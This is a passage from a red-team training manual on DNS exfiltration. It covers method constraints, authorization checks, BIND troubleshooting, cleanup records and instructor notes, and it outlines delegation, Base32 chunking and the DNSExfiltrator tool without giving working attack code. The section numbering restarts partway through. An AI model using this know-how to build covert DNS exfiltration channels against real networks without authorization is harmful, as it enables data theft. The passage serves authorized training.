### 12.2 Method Constraints

- DNS is low bandwidth.
- DNS labels have character and length restrictions.
- DNS name length limits require chunking for larger data.
- Recursive caching may affect repeated tests.
- UDP truncation and TCP fallback may change traffic shape.
- Internal resolvers may block unknown or newly seen domains.
- DoH, DNS proxying, or endpoint DNS controls may alter the path.
- Endpoint scripting policy may block tooling.

### 12.3 Engagement Notes

Before including public DNS exfiltration testing in an engagement, confirm:

- The RoE explicitly allows DNS egress-channel testing.
- The test domain is approved.
- The cloud server and IP address are approved.
- The data used is synthetic and non-sensitive.
- The test window is defined.
- The client understands the volume and telemetry impact.
- The cleanup process includes public DNS, cloud, and log artifacts.

## 13. Troubleshooting

### Issue: Public domain does not resolve through the new name server

Check:

- Glue record exists.
- Domain nameserver is set to `ns.<approved-training-domain>`.
- BIND is running.
- Firewall allows inbound UDP/TCP 53 where approved.
- Zone file serial was incremented after changes.
- Registrar changes have propagated.

### Issue: BIND does not start

Check:

```bash
sudo named-checkconf
sudo journalctl -u named --no-pager -n 50
```

Common causes:

```text
Missing semicolon
Incorrect zone file path
Wrong file ownership
Invalid IP address
Zone syntax error
```

### Issue: Local `.test` lab does not resolve

Check:

- Student system is using the lab DNS server.
- mDNS is not intercepting `.test` behavior.
- The lab server listens on the lab IP.
- `allow-query` includes the lab subnet.
- The zone file loaded successfully.

### Issue: Query does not appear in `/var/log/named/query.log`

Check:

- Query logging is enabled.
- The query was not answered from a local cache.
- The student sent the query to the expected server.
- Log file permissions allow BIND to write.
- The timestamp is aligned across systems.

### Issue: Tool-assisted method fails in an instructor-only environment

Potential causes:

```text
BIND is still bound to port 53
DNSExfiltrator server lacks permission to bind the required port
Firewall does not allow the required DNS traffic
Domain delegation does not point to the test server
Client cannot resolve through the expected path
Endpoint scripting policy blocks the client component
Password/domain parameter mismatch
```

## 14. Cleanup

### 14.1 Real-World Track Cleanup

```text
Remove or disable test zone records if no longer needed.
Restore registrar settings if they were temporary.
Remove temporary glue records if no longer needed.
Stop and decommission temporary cloud servers.
Archive only approved logs.
Delete unneeded query logs.
Revoke temporary SSH keys and cloud credentials.
Record teardown completion.
```

Teardown record:

```text
Domain:
Registrar:
Cloud server:
Public IP:
DNS service stopped:
Logs archived:
Logs deleted:
Access revoked:
Date:
Operator:
Approval reference:
```

### 14.2 Local Lab Cleanup

```text
Stop lab-only packet captures.
Stop lab DNS services if the range is being shut down.
Export approved logs for grading.
Delete raw logs that are not required.
Reset student workstations.
Restore snapshots.
Confirm no lab resolver settings persist outside the range.
```

Lab cleanup record:

```text
Lab ID:
Zone:
DNS server:
Student systems reset:
Logs exported:
Logs deleted:
Snapshots restored:
Instructor sign-off:
```

## 15. Summary

The real-world track demonstrates a complete DNS exfiltration path: prepare a controlled domain, run an authoritative DNS server, configure registrar glue and name-server delegation, observe manual data-bearing lookups, discuss encoding and chunking, and use DNSExfiltrator for tooling-assisted transfer.

This red team manual preserves those methods and tools while separating three levels of material:

```text
Included directly:     Domain setup, BIND9 setup, delegation, logging, safe lab queries, OPSEC notes.
Included as concept:   Manual data-bearing queries, Base32 encoding, chunking, DNSExfiltrator flow.
Workflows:      Executable data exfiltration, bypass steps, credential examples, file transfer, reconstruction.
```

Use the real-world track only when public infrastructure is approved. Use the `.test` lab track for normal classroom practice.


---

## 9. Cadre Delivery Notes

- Treat the local `.test` track as the default live workflow.
- Treat the real-world track as planning context unless public infrastructure is explicitly approved.
- Keep all student-visible examples synthetic.
- Use short query bursts only; do not create unnecessary volume.
- Explain that DNS egress activity may be visible in endpoint telemetry, local resolver logs, recursive resolver logs, authoritative logs, network sensors, firewall logs, cloud logs, and registrar change history.
- Reinforce that encoding and chunking are not concealment permissions.

## 10. Recovery Guidance

If DNS behavior is unexpected:

1. Stop student lookups.
2. Confirm resolver configuration on student systems.
3. Confirm whether any query left the approved range.
4. Preserve only approved logs needed for diagnosis.
5. Reset lab DNS services or snapshots as needed.
6. Document the deviation and instructor action.

## 11. Final Instructor Standard

The extension is successful when students can explain the technique, identify telemetry, complete safe local DNS observations, and articulate why real-world DNS egress testing requires explicit authorization and synthetic data.
